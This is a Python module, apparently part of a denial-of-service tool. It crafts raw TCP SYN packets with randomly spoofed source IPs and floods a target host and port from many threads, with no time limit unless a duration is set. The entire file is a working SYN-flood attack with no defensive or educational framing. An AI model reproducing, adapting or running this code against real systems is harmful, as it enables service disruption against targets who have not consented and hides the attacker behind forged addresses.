import random
import socket
import struct
import threading

from utils.stats import Stats


def _checksum(data):
    if len(data) % 2:
        data += b"\x00"
    s = sum(struct.unpack(f"!{len(data)//2}H", data))
    s = (s >> 16) + (s & 0xFFFF)
    s += s >> 16
    return ~s & 0xFFFF


def _build_syn(src_ip, dst_ip, src_port, dst_port):
    ip_ihl_ver = 0x45
    ip_tos = 0
    ip_tot_len = 40
    ip_id = random.randint(1, 65535)
    ip_frag = 0
    ip_ttl = 64
    ip_proto = 6
    ip_check = 0
    ip_src = socket.inet_aton(src_ip)
    ip_dst = socket.inet_aton(dst_ip)

    ip_header = struct.pack(
        "!BBHHHBBH4s4s",
        ip_ihl_ver, ip_tos, ip_tot_len, ip_id, ip_frag,
        ip_ttl, ip_proto, ip_check, ip_src, ip_dst,
    )
    ip_check = _checksum(ip_header)
    ip_header = struct.pack(
        "!BBHHHBBH4s4s",
        ip_ihl_ver, ip_tos, ip_tot_len, ip_id, ip_frag,
        ip_ttl, ip_proto, ip_check, ip_src, ip_dst,
    )

    seq = random.randint(0, 4294967295)
    ack = 0
    data_offset = (5 << 4)
    flags = 0x02  # SYN
    window = socket.htons(5840)
    urg = 0
    tcp_header = struct.pack(
        "!HHLLBBHHH",
        src_port, dst_port, seq, ack, data_offset, flags, window, 0, urg,
    )
    pseudo = ip_src + ip_dst + struct.pack("!BBH", 0, ip_proto, len(tcp_header))
    tcp_check = _checksum(pseudo + tcp_header)
    tcp_header = struct.pack(
        "!HHLLBBHHH",
        src_port, dst_port, seq, ack, data_offset, flags, window, tcp_check, urg,
    )
    return ip_header + tcp_header


def _random_ip():
    return ".".join(str(random.randint(1, 254)) for _ in range(4))


def _worker(dst_ip, dst_port, duration, stats, stop_event):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
    except PermissionError:
        print("[!] SYN flood needs root/admin. Run with sudo.")
        stop_event.set()
        return
    sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)

    import time
    end = time.time() + duration if duration else None
    while not stop_event.is_set():
        pkt = _build_syn(_random_ip(), dst_ip, random.randint(1024, 65535), dst_port)
        try:
            sock.sendto(pkt, (dst_ip, 0))
            stats.add(1, len(pkt))
        except OSError:
            stats.error()
        if end and time.time() >= end:
            stop_event.set()
            break
    sock.close()


def launch(host, port, threads, duration=None, label="SYN"):
    stop_event = threading.Event()
    stats = Stats(label)
    stats.start()

    workers = [
        threading.Thread(
            target=_worker,
            args=(host, port, duration, stats, stop_event),
            daemon=True,
        )
        for _ in range(threads)
    ]
    for w in workers:
        w.start()

    try:
        if duration:
            stop_event.wait(duration)
        else:
            import time
            while True:
                time.sleep(1)
    except KeyboardInterrupt:
        stop_event.set()
    finally:
        stop_event.set()
        for w in workers:
            w.join(timeout=2)
        stats.stop()
        stats.summary()
